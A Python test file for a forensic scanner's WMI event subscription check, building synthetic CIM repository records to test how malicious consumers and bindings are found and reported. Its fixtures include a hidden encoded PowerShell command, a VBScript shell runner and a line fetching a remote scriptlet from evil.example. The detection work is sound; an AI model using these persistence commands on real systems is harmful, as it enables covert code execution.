"""Tests for the WMI event subscription check (T1546.003) and its repository reader."""

from __future__ import annotations

import hashlib
import struct
from pathlib import Path
from typing import TYPE_CHECKING
from unittest.mock import MagicMock

import pytest
from pyrsistencesniper.core import ledger
from pyrsistencesniper.core.models import AccessLevel, FileWriteTime
from pyrsistencesniper.plugins.windows.T1546 import wmi_subscriptions
from pyrsistencesniper.plugins.windows.T1546.wmi_subscriptions import (
    _MAX_SHOWN_CHARS,
    _OVERLAP_BYTES,
    _WINDOW_BYTES,
    WmiEventSubscription,
)

from ...conftest import link_directory
from .conftest import make_plugin

if TYPE_CHECKING:
    from typing import BinaryIO


_REPOSITORY_FOLDER = ("Windows", "System32", "wbem", "Repository")
_XP_REPOSITORY_FOLDER = (*_REPOSITORY_FOLDER, "FS")
_OBJECTS_FILE = r"Windows\System32\wbem\Repository\OBJECTS.DATA"
_XP_OBJECTS_FILE = r"Windows\System32\wbem\Repository\FS\OBJECTS.DATA"
_COMMAND_LINE_CONSUMER = "CommandLineEventConsumer"
_ACTIVE_SCRIPT_CONSUMER = "ActiveScriptEventConsumer"
_EVENT_LOG_CONSUMER = "NTEventLogEventConsumer"
_HEADER_TO_HEAP_BYTES = 32
_HEAP_LENGTH = struct.Struct("<I")
_HEAP_LENGTH_FLAG = 0x8000_0000
_RECORD_GAP = bytes(64)
_SMALL_BUDGET = 5

_CLASS_DEFINITION = (
    b"\x00__EventConsumer\x00"
    b"ActiveScriptEventConsumer\x00\x00locale\x00\x00KillTimeout\x00"
    b"CommandLineTemplate\x00\x00string\x00\x00Description\x00"
    b"Command line string\x00\x00CreateNewConsole\x00"
    b"ScriptText\x00\x00string\x00\x00CIMTYPE\x00\x00ToSubclass\x00"
    b"Results are undefined if both properties are assigned values.\x00"
)

_CONSUMER_NAME = "Evil"
_FILTER_NAME = "EvilFilter"
_SHELL_COMMAND = "cmd.exe /c evil"
_COMMAND = "powershell.exe -nop -w hidden -enc AAAA"
_LONG_PAYLOAD = "powershell.exe -nop -w hidden -enc " + "QQBB" * 90
_LONG_PAYLOAD_SHOWN = f"{_LONG_PAYLOAD[:_MAX_SHOWN_CHARS]} ... (395 characters)"
_SCRIPT = 'GetObject("script:http://evil.example/payload.sct")'


def _bound_value(consumer_class: str, consumer_name: str, filter_name: str) -> str:
    """Return the value of a row for a consumer bound to a filter, payload left out."""
    return f'{consumer_class} "{consumer_name}" bound to filter "{filter_name}"'


def _instance_value(class_name: str, *values: str) -> str:
    """Return the value of a row for an unbound instance holding the given values."""
    return f"{class_name} instance: {' | '.join(values)}"


_BINDING_VALUE = _bound_value(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
_SCRIPT_BINDING_VALUE = _bound_value(
    _ACTIVE_SCRIPT_CONSUMER, _CONSUMER_NAME, _FILTER_NAME
)
_INSTANCE_VALUE = _instance_value(
    _COMMAND_LINE_CONSUMER, _SHELL_COMMAND, _CONSUMER_NAME
)
_LONG_INSTANCE_VALUE = _instance_value(
    _COMMAND_LINE_CONSUMER, _LONG_PAYLOAD_SHOWN, _CONSUMER_NAME
)


def _class_header(class_name: str) -> bytes:
    """Return the hashed class name that heads an instance record of a class."""
    name = class_name.upper().encode("utf-16-le")
    return hashlib.sha256(name).hexdigest().upper().encode("utf-16-le")


def _heap_string(text: str) -> bytes:
    """Return text as a heap stores it: an ASCII flag, the characters, a terminator."""
    return b"\x00" + text.encode("ascii") + b"\x00"


def _heap(class_name: str, values: list[str]) -> bytes:
    """Return an instance heap: the class name, then each value, as heap strings."""
    return b"".join(_heap_string(text) for text in [class_name, *values])


def _carved_instance(class_name: str, values: list[str]) -> bytes:
    """Build an instance record whose heap states no length, as carving finds one."""
    return (
        _class_header(class_name)
        + bytes(_HEADER_TO_HEAP_BYTES)
        + _heap(class_name, values)
    )


def _windows_instance(
    class_name: str, values: list[str], declared_length: int | None = None
) -> bytes:
    """Build a record as Windows writes it, its heap preceded by the flagged length."""
    heap = _heap(class_name, values)
    length = len(heap) if declared_length is None else declared_length
    return (
        _class_header(class_name)
        + bytes(_HEADER_TO_HEAP_BYTES - _HEAP_LENGTH.size)
        + _HEAP_LENGTH.pack(_HEAP_LENGTH_FLAG | length)
        + heap
    )


def _object_path(class_name: str, name: str) -> bytes:
    """Return the object path naming an instance by its Name key, as a heap string."""
    return _heap_string(f'{class_name}.Name="{name}"')


def _binding_record(consumer_class: str, consumer_name: str, filter_name: str) -> bytes:
    """Build a filter-to-consumer binding naming both sides by object path."""
    return _object_path(consumer_class, consumer_name) + _object_path(
        "__EventFilter", filter_name
    )


def _binding_flood(count: int) -> bytes:
    """Build count bindings of numbered consumers to the one filter."""
    return b"".join(
        _binding_record(
            _COMMAND_LINE_CONSUMER, f"{_CONSUMER_NAME}{index}", _FILTER_NAME
        )
        for index in range(count)
    )


def _plugin_with(
    tmp_path: Path, repository: bytes, *, xp_layout: bool = False
) -> WmiEventSubscription:
    """Write the repository as OBJECTS.DATA under tmp_path and return a plugin on it."""
    parts = _XP_REPOSITORY_FOLDER if xp_layout else _REPOSITORY_FOLDER
    folder = tmp_path.joinpath(*parts)
    folder.mkdir(parents=True)
    (folder / "OBJECTS.DATA").write_bytes(repository)
    plugin = make_plugin(WmiEventSubscription, tmp_path)
    assert isinstance(plugin, WmiEventSubscription)
    return plugin


def _finding_values(tmp_path: Path, repository: bytes) -> list[str]:
    """Scan an image holding the repository and return the value of each finding."""
    return [finding.value for finding in _plugin_with(tmp_path, repository).run()]


def _at_offset(offset: int, record: bytes, trailing: int) -> bytes:
    """Place a record at an absolute offset in an otherwise empty repository."""
    return bytes(offset) + record + bytes(trailing)


def _shrink_budget(monkeypatch: pytest.MonkeyPatch) -> None:
    """Shrink the record budget so a test repository of a few records spends it."""
    monkeypatch.setattr(wmi_subscriptions, "_MAX_EXAMINED_RECORDS", _SMALL_BUDGET)


def _budget_message(repository_size: int) -> str:
    """Return the lost coverage a scan records when it spends the small budget."""
    return (
        f"stopped after examining {_SMALL_BUDGET} consumer and binding records of "
        f"the {repository_size} byte repository"
    )


class _WatchedHandle:
    """A binary handle that records the size of every read the scan asks for."""

    def __init__(self, handle: BinaryIO, sizes: list[int]) -> None:
        """Wrap a real handle, recording the size of every read into sizes."""
        self._handle = handle
        self._sizes = sizes

    def read(self, size: int) -> bytes:
        """Record the requested size and return the bytes the real handle gives."""
        self._sizes.append(size)
        return self._handle.read(size)

    def __enter__(self) -> _WatchedHandle:
        """Enter the context, standing in for the real file handle."""
        return self

    def __exit__(self, *exc_info: object) -> None:
        """Close the real file handle."""
        self._handle.close()


class _WatchedPath:
    """A repository path that opens its file under watch."""

    def __init__(self, path: Path, sizes: list[int]) -> None:
        """Watch the file at path, recording the size of every read into sizes."""
        self._path = path
        self._sizes = sizes

    def open(self, mode: str) -> _WatchedHandle:
        """Open the real file, recording the size of every read."""
        return _WatchedHandle(self._path.open(mode), self._sizes)


def test_class_definition_alone_yields_nothing(tmp_path: Path) -> None:
    """The consumer schema Windows ships, property names and all, yields no finding."""
    repository = _RECORD_GAP + _CLASS_DEFINITION + _RECORD_GAP

    assert _finding_values(tmp_path, repository) == []


def test_binding_names_the_consumer(tmp_path: Path) -> None:
    """A binding's object path alone reports the consumer and its filter."""
    repository = _RECORD_GAP + _binding_record(
        _COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME
    )

    findings = _plugin_with(tmp_path, repository).run()

    assert [
        (finding.path, finding.value, finding.access_gained, finding.time_evidence)
        for finding in findings
    ] == [
        (
            _OBJECTS_FILE,
            _BINDING_VALUE,
            AccessLevel.SYSTEM,
            (FileWriteTime(path=_OBJECTS_FILE, weak=True),),
        )
    ]


def test_description_holds_for_a_consumer_that_runs_nothing(tmp_path: Path) -> None:
    """An event log consumer's row carries the description shared by every class."""
    repository = _binding_record(_EVENT_LOG_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)

    (finding,) = _plugin_with(tmp_path, repository).run()

    assert finding.description == (
        "A WMI event consumer recorded in the CIM repository. When bound to an "
        "event filter, it acts each time the filter's event occurs, across "
        "reboots: a CommandLineEventConsumer starts a program, an "
        "ActiveScriptEventConsumer runs a script."
    )


def test_binding_takes_its_payload_from_the_consumer_it_names(tmp_path: Path) -> None:
    """The payload is read from the heap of the instance the binding names."""
    repository = (
        _carved_instance(_COMMAND_LINE_CONSUMER, [_COMMAND, _CONSUMER_NAME])
        + _RECORD_GAP
        + _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    )

    assert _finding_values(tmp_path, repository) == [f"{_BINDING_VALUE}: {_COMMAND}"]


def test_payload_is_the_longest_value_beside_the_name(tmp_path: Path) -> None:
    """Wherever the heap stores the name, the longest other value is the payload."""
    repository = (
        _carved_instance(_ACTIVE_SCRIPT_CONSUMER, [_CONSUMER_NAME, "VBScript", _SCRIPT])
        + _RECORD_GAP
        + _binding_record(_ACTIVE_SCRIPT_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    )

    assert _finding_values(tmp_path, repository) == [
        f"{_SCRIPT_BINDING_VALUE}: {_SCRIPT}"
    ]


def test_unbound_instance_is_reported(tmp_path: Path) -> None:
    """A consumer whose binding was deleted is reported from its uncompacted record."""
    repository = _carved_instance(
        _COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME]
    )

    assert _finding_values(tmp_path, repository) == [_INSTANCE_VALUE]


def test_carved_heap_ends_at_the_next_record(tmp_path: Path) -> None:
    """A carved heap ends at a system class name, which keeps a filter's query out."""
    query = "SELECT * FROM __InstanceModificationEvent"
    repository = _carved_instance(
        _COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME]
    ) + _heap("__EventFilter", [r"root\cimv2", query])

    assert _finding_values(tmp_path, repository) == [_INSTANCE_VALUE]


def test_runs_shorter_than_four_characters_are_left_out(tmp_path: Path) -> None:
    """Three printable bytes are noise between values, four are a value."""
    shortest_value = "abcd"
    repository = _carved_instance(
        _COMMAND_LINE_CONSUMER, ["abc", shortest_value, "xy", _CONSUMER_NAME]
    )

    assert _finding_values(tmp_path, repository) == [
        _instance_value(_COMMAND_LINE_CONSUMER, shortest_value, _CONSUMER_NAME)
    ]


def test_value_running_to_the_end_of_the_repository_is_kept(tmp_path: Path) -> None:
    """A last value that the end of the file leaves unterminated is kept."""
    record = _carved_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND])

    assert _finding_values(tmp_path, record.rstrip(b"\x00")) == [
        _instance_value(_COMMAND_LINE_CONSUMER, _SHELL_COMMAND)
    ]


def test_xp_layout_is_scanned(tmp_path: Path) -> None:
    """The Repository/FS layout of Windows XP is scanned."""
    repository = _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)

    findings = _plugin_with(tmp_path, repository, xp_layout=True).run()

    assert [(finding.path, finding.value) for finding in findings] == [
        (_XP_OBJECTS_FILE, _BINDING_VALUE)
    ]


def test_missing_repository_yields_nothing(tmp_path: Path) -> None:
    """An image without a CIM repository produces no findings and no lost coverage."""
    assert make_plugin(WmiEventSubscription, tmp_path).run() == []
    assert ledger.failures() == ()


def test_empty_repository_yields_nothing(tmp_path: Path) -> None:
    """A repository file of no bytes yields no finding and no lost coverage."""
    assert _finding_values(tmp_path, b"") == []
    assert ledger.failures() == ()


def test_duplicate_bindings_report_once(tmp_path: Path) -> None:
    """An uncompacted repository keeps stale copies, so a binding is reported once."""
    binding = _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)

    assert _finding_values(tmp_path, binding + _RECORD_GAP + binding) == [
        _BINDING_VALUE
    ]


def test_consumer_bound_to_two_filters_is_reported_for_each(tmp_path: Path) -> None:
    """A binding is keyed by its filter and consumer together, so each filter shows."""
    filter_names = ("AtLogon", "EveryMinute")
    repository = _windows_instance(
        _COMMAND_LINE_CONSUMER, [_COMMAND, _CONSUMER_NAME]
    ) + b"".join(
        _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, filter_name)
        for filter_name in filter_names
    )

    assert _finding_values(tmp_path, repository) == [
        f"{_bound_value(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, filter_name)}: "
        f"{_COMMAND}"
        for filter_name in filter_names
    ]


def test_binding_without_a_filter_reports_its_consumer(tmp_path: Path) -> None:
    """A consumer path with no filter path after it reports the consumer and payload."""
    repository = _windows_instance(
        _COMMAND_LINE_CONSUMER, [_COMMAND, _CONSUMER_NAME]
    ) + _object_path(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME)

    assert _finding_values(tmp_path, repository) == [
        f'{_COMMAND_LINE_CONSUMER} "{_CONSUMER_NAME}": {_COMMAND}'
    ]


def test_escapes_in_the_names_of_a_binding_are_undone(tmp_path: Path) -> None:
    """An object path escapes a backslash or quote in a name, and the scan undoes it."""
    name = 'Evil\\Consumer "1"'
    filter_name = "Evil\\Filter"
    repository = _windows_instance(
        _COMMAND_LINE_CONSUMER, [_COMMAND, name]
    ) + _binding_record(
        _COMMAND_LINE_CONSUMER, r"Evil\\Consumer \"1\"", r"Evil\\Filter"
    )

    assert _finding_values(tmp_path, repository) == [
        f"{_bound_value(_COMMAND_LINE_CONSUMER, name, filter_name)}: {_COMMAND}"
    ]


def test_namesake_of_another_class_stays_unbound(tmp_path: Path) -> None:
    """A binding names its class too, so a namesake of another class is reported."""
    stock_name = "SCM Event Log Consumer"
    stock_filter = "SCM Event Log Filter"
    stock_source = "Service Control Manager"
    repository = (
        _windows_instance(_EVENT_LOG_CONSUMER, [stock_name, stock_source])
        + _windows_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, stock_name])
        + _binding_record(_EVENT_LOG_CONSUMER, stock_name, stock_filter)
    )

    assert _finding_values(tmp_path, repository) == [
        f"{_bound_value(_EVENT_LOG_CONSUMER, stock_name, stock_filter)}: "
        f"{stock_source}",
        _instance_value(_COMMAND_LINE_CONSUMER, _SHELL_COMMAND, stock_name),
    ]


def test_changed_copy_of_a_bound_consumer_is_reported(tmp_path: Path) -> None:
    """Two copies of a bound consumer with different payloads are both shown."""
    repository = (
        _windows_instance(_COMMAND_LINE_CONSUMER, [_COMMAND, _CONSUMER_NAME])
        + _windows_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME])
        + _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    )

    assert _finding_values(tmp_path, repository) == [
        f"{_BINDING_VALUE}: {_COMMAND}",
        _INSTANCE_VALUE,
    ]


def test_identical_copies_of_a_consumer_report_once(tmp_path: Path) -> None:
    """Stale copies of an unbound consumer that agree in every value count once."""
    record = _windows_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME])

    assert _finding_values(tmp_path, record + record) == [_INSTANCE_VALUE]


def test_declared_heap_keeps_an_underscored_name(tmp_path: Path) -> None:
    """A declared heap holds values to its end, a name opening with __ included."""
    name = "__Evil"
    repository = _windows_instance(
        _ACTIVE_SCRIPT_CONSUMER, [name, "VBScript", _SCRIPT]
    ) + _binding_record(_ACTIVE_SCRIPT_CONSUMER, name, _FILTER_NAME)

    assert _finding_values(tmp_path, repository) == [
        f"{_bound_value(_ACTIVE_SCRIPT_CONSUMER, name, _FILTER_NAME)}: {_SCRIPT}"
    ]


def test_bound_command_line_is_handed_to_resolution_whole(tmp_path: Path) -> None:
    """The command line is passed on uncut even where the value shows it cut."""
    repository = (
        _windows_instance(_COMMAND_LINE_CONSUMER, [_LONG_PAYLOAD, _CONSUMER_NAME])
        + _RECORD_GAP
        + _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    )

    (finding,) = _plugin_with(tmp_path, repository).run()

    assert finding.command == _LONG_PAYLOAD
    assert finding.value == f"{_BINDING_VALUE}: {_LONG_PAYLOAD_SHOWN}"


def test_command_line_consumer_is_classified_by_its_launcher(tmp_path: Path) -> None:
    """A PowerShell consumer resolves as a LOLBin run through its launcher."""
    repository = (
        _carved_instance(_COMMAND_LINE_CONSUMER, [_COMMAND, _CONSUMER_NAME])
        + _RECORD_GAP
        + _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    )
    plugin = _plugin_with(tmp_path, repository)

    (finding,) = plugin.run()
    resolved = plugin.context.resolve(finding)

    assert resolved.launcher == "powershell.exe"
    assert resolved.is_lolbin is True


def test_tab_separated_command_line_resolves_through_its_launcher(
    tmp_path: Path,
) -> None:
    """Tabs inside a command line keep it one value, resolved through its launcher."""
    command = _COMMAND.replace(" ", "\t")
    repository = _windows_instance(
        _COMMAND_LINE_CONSUMER, [command, _CONSUMER_NAME]
    ) + _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    plugin = _plugin_with(tmp_path, repository)

    (finding,) = plugin.run()
    resolved = plugin.context.resolve(finding)

    assert (finding.value, finding.command) == (f"{_BINDING_VALUE}: {command}", command)
    assert (resolved.launcher, resolved.is_lolbin) == ("powershell.exe", True)


def test_two_line_script_is_one_value_shown_whole(tmp_path: Path) -> None:
    """A script keeps its line breaks inside one value, so the row shows every line."""
    script = (
        f'Set shell = CreateObject("WScript.Shell")\r\nshell.Run "{_SHELL_COMMAND}", 0'
    )
    repository = _windows_instance(
        _ACTIVE_SCRIPT_CONSUMER, [_CONSUMER_NAME, "VBScript", script]
    ) + _binding_record(_ACTIVE_SCRIPT_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)

    assert _finding_values(tmp_path, repository) == [
        f"{_SCRIPT_BINDING_VALUE}: {script}"
    ]


def test_unbound_instance_resolves_its_longest_value(tmp_path: Path) -> None:
    """Without a binding to name the instance, the longest value is the command."""
    repository = _carved_instance(
        _COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME]
    )

    (finding,) = _plugin_with(tmp_path, repository).run()

    assert finding.command == _SHELL_COMMAND


def test_consumer_that_starts_no_program_resolves_nothing(tmp_path: Path) -> None:
    """A script or logging consumer has no command line to read a file from."""
    repository = (
        _carved_instance(_ACTIVE_SCRIPT_CONSUMER, [_CONSUMER_NAME, _SHELL_COMMAND])
        + _RECORD_GAP
        + _binding_record(_ACTIVE_SCRIPT_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
        + _binding_record(_EVENT_LOG_CONSUMER, "SCM", "SCM Filter")
    )

    findings = _plugin_with(tmp_path, repository).run()

    assert [finding.command for finding in findings] == ["", ""]


def test_record_straddling_a_window_boundary_is_reported(tmp_path: Path) -> None:
    """A consumer written across the read boundary stays one record."""
    record = _carved_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME])
    repository = _at_offset(_WINDOW_BYTES - 60, record, _WINDOW_BYTES)

    assert _finding_values(tmp_path, repository) == [_INSTANCE_VALUE]


def test_binding_split_across_windows_keeps_its_filter(tmp_path: Path) -> None:
    """The filter named after the boundary still reaches the consumer beside it."""
    record = _binding_record(_COMMAND_LINE_CONSUMER, _CONSUMER_NAME, _FILTER_NAME)
    repository = _at_offset(_WINDOW_BYTES - 20, record, _WINDOW_BYTES)

    assert _finding_values(tmp_path, repository) == [_BINDING_VALUE]


def test_record_beyond_the_first_window_is_reported(tmp_path: Path) -> None:
    """A repository larger than one read is scanned to its end."""
    record = _carved_instance(_ACTIVE_SCRIPT_CONSUMER, [_CONSUMER_NAME, _SCRIPT])
    repository = _at_offset(2 * _WINDOW_BYTES + 1000, record, 4096)

    assert _finding_values(tmp_path, repository) == [
        _instance_value(_ACTIVE_SCRIPT_CONSUMER, _CONSUMER_NAME, _SCRIPT)
    ]


def test_record_inside_the_window_overlap_is_reported_once(tmp_path: Path) -> None:
    """A record that two consecutive reads both hold is reported once."""
    record = _carved_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME])
    repository = _at_offset(_WINDOW_BYTES - _OVERLAP_BYTES // 2, record, _WINDOW_BYTES)

    assert _finding_values(tmp_path, repository) == [_INSTANCE_VALUE]


def test_class_definition_across_windows_yields_nothing(tmp_path: Path) -> None:
    """A class definition split across two read windows yields no finding."""
    repository = _at_offset(_WINDOW_BYTES - 40, _CLASS_DEFINITION, _WINDOW_BYTES)

    assert _finding_values(tmp_path, repository) == []


def test_long_payload_is_cut_in_the_value_and_the_cut_is_marked(tmp_path: Path) -> None:
    """A command line past the display limit keeps its name and says it was cut."""
    name, filter_name = "LongPayloadConsumer", "LongPayloadFilter"
    repository = (
        _windows_instance(_COMMAND_LINE_CONSUMER, [_LONG_PAYLOAD, name])
        + _RECORD_GAP
        + _binding_record(_COMMAND_LINE_CONSUMER, name, filter_name)
    )

    assert _finding_values(tmp_path, repository) == [
        f"{_bound_value(_COMMAND_LINE_CONSUMER, name, filter_name)}: "
        f"{_LONG_PAYLOAD_SHOWN}"
    ]


def test_payload_at_the_display_limit_is_shown_whole(tmp_path: Path) -> None:
    """A value of exactly the limit is shown whole, without a cut marker."""
    payload = _SHELL_COMMAND.ljust(_MAX_SHOWN_CHARS, "A")
    repository = _windows_instance(_COMMAND_LINE_CONSUMER, [payload, _CONSUMER_NAME])

    assert _finding_values(tmp_path, repository) == [
        _instance_value(_COMMAND_LINE_CONSUMER, payload, _CONSUMER_NAME)
    ]


def test_long_payload_without_a_declared_length_keeps_the_name(tmp_path: Path) -> None:
    """A carved record stating no heap length is read past a long command line."""
    repository = _carved_instance(
        _COMMAND_LINE_CONSUMER, [_LONG_PAYLOAD, _CONSUMER_NAME]
    )

    assert _finding_values(tmp_path, repository) == [_LONG_INSTANCE_VALUE]


def test_class_hash_without_a_heap_yields_nothing(tmp_path: Path) -> None:
    """A hashed class name with no instance heap behind it yields no finding."""
    repository = _class_header(_COMMAND_LINE_CONSUMER) + bytes(2048)

    assert _finding_values(tmp_path, repository) == []


def test_crowded_heap_contributes_six_values(tmp_path: Path) -> None:
    """One record contributes at most six values to its description."""
    values = [f"value{index}" for index in range(20)]
    repository = _windows_instance(_COMMAND_LINE_CONSUMER, values)

    assert _finding_values(tmp_path, repository) == [
        _instance_value(_COMMAND_LINE_CONSUMER, *values[:6])
    ]


def test_each_instance_value_is_cut_on_its_own(tmp_path: Path) -> None:
    """Each value of a record is cut to the display limit on its own."""
    repository = _windows_instance(
        _COMMAND_LINE_CONSUMER, [_LONG_PAYLOAD, _LONG_PAYLOAD, _CONSUMER_NAME]
    )

    assert _finding_values(tmp_path, repository) == [
        _instance_value(
            _COMMAND_LINE_CONSUMER,
            _LONG_PAYLOAD_SHOWN,
            _LONG_PAYLOAD_SHOWN,
            _CONSUMER_NAME,
        )
    ]


def test_long_payload_across_a_window_boundary_keeps_its_name(tmp_path: Path) -> None:
    """A long consumer written across the read boundary stays one record."""
    record = _windows_instance(_COMMAND_LINE_CONSUMER, [_LONG_PAYLOAD, _CONSUMER_NAME])
    repository = _at_offset(_WINDOW_BYTES - 200, record, _WINDOW_BYTES)

    assert _finding_values(tmp_path, repository) == [_LONG_INSTANCE_VALUE]


def test_declared_heap_length_stops_at_the_record_end(tmp_path: Path) -> None:
    """The length the record declares keeps a neighbour's values out of the finding."""
    repository = (
        _windows_instance(_COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME])
        + _heap_string("SomeOtherRecordValue")
        + _heap_string(r"root\cimv2")
    )

    assert _finding_values(tmp_path, repository) == [_INSTANCE_VALUE]


def test_declared_length_shorter_than_the_class_name_is_ignored(tmp_path: Path) -> None:
    """A declared heap length shorter than the class name is ignored."""
    repository = _windows_instance(
        _COMMAND_LINE_CONSUMER, [_SHELL_COMMAND, _CONSUMER_NAME], declared_length=1
    )

    assert _finding_values(tmp_path, repository) == [_INSTANCE_VALUE]


def test_repository_is_read_one_window_at_a_time(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The repository is read one window at a time, however large it is."""
    plugin = _plugin_with(tmp_path, bytes(2 * _WINDOW_BYTES + 1000))
    sizes: list[int] = []
    monkeypatch.setattr(
        wmi_subscriptions, "io_path", lambda path: _WatchedPath(path, sizes)
    )

    plugin.run()

    assert sizes == [_WINDOW_BYTES] * 4


def test_unreadable_repository_is_reported_as_lost_coverage(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A repository that refuses to open is recorded as lost coverage."""
    plugin = _plugin_with(tmp_path, bytes(4096))
    locked = MagicMock()
    locked.open.side_effect = PermissionError(13, "Access is denied")
    monkeypatch.setattr(wmi_subscriptions, "io_path", lambda path: locked)

    assert plugin.run() == []
    (failure,) = ledger.failures()
    assert failure.check_id == WmiEventSubscription.definition.id
    assert failure.artifact == _OBJECTS_FILE
    assert failure.error == "PermissionError: [Errno 13] Access is denied"


def test_repository_linked_out_of_the_image_is_skipped(tmp_path: Path) -> None:
    """A Repository folder that is a link onto the analyst's disk is skipped."""
    outside = tmp_path / "host"
    outside.mkdir()
    (outside / "OBJECTS.DATA").write_bytes(
        _binding_record(_COMMAND_LINE_CONSUMER, "HostConsumer", "HostFilter")
    )
    image = tmp_path / "image"
    link = image.joinpath(*_REPOSITORY_FOLDER)
    link.parent.mkdir(parents=True)
    link_directory(link, outside)

    assert make_plugin(WmiEventSubscription, image).run() == []


def test_record_flood_stops_the_scan_and_says_so(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Records past the budget are left unexamined, and the cut is recorded."""
    _shrink_budget(monkeypatch)
    flood = _binding_flood(_SMALL_BUDGET + 3)

    values = _finding_values(tmp_path, flood)

    assert values == [
        _bound_value(_COMMAND_LINE_CONSUMER, f"{_CONSUMER_NAME}{index}", _FILTER_NAME)
        for index in range(_SMALL_BUDGET)
    ]
    (failure,) = ledger.failures()
    assert failure.check_id == WmiEventSubscription.definition.id
    assert failure.artifact == _OBJECTS_FILE
    assert failure.error == _budget_message(len(flood))


def test_records_that_yield_nothing_spend_the_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Headers with no values behind them spend the budget like any other record."""
    _shrink_budget(monkeypatch)
    empty_heaps = _windows_instance(_COMMAND_LINE_CONSUMER, []) * (_SMALL_BUDGET + 3)
    repository = empty_heaps + _binding_record(
        _COMMAND_LINE_CONSUMER, "Late", "LateFilter"
    )

    assert _finding_values(tmp_path, repository) == []
    (failure,) = ledger.failures()
    assert failure.error == _budget_message(len(repository))


def test_repository_holding_exactly_the_budget_loses_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A repository that ends where the budget does is reported whole."""
    _shrink_budget(monkeypatch)
    repository = _binding_flood(_SMALL_BUDGET)

    assert len(_finding_values(tmp_path, repository)) == _SMALL_BUDGET
    assert ledger.failures() == ()
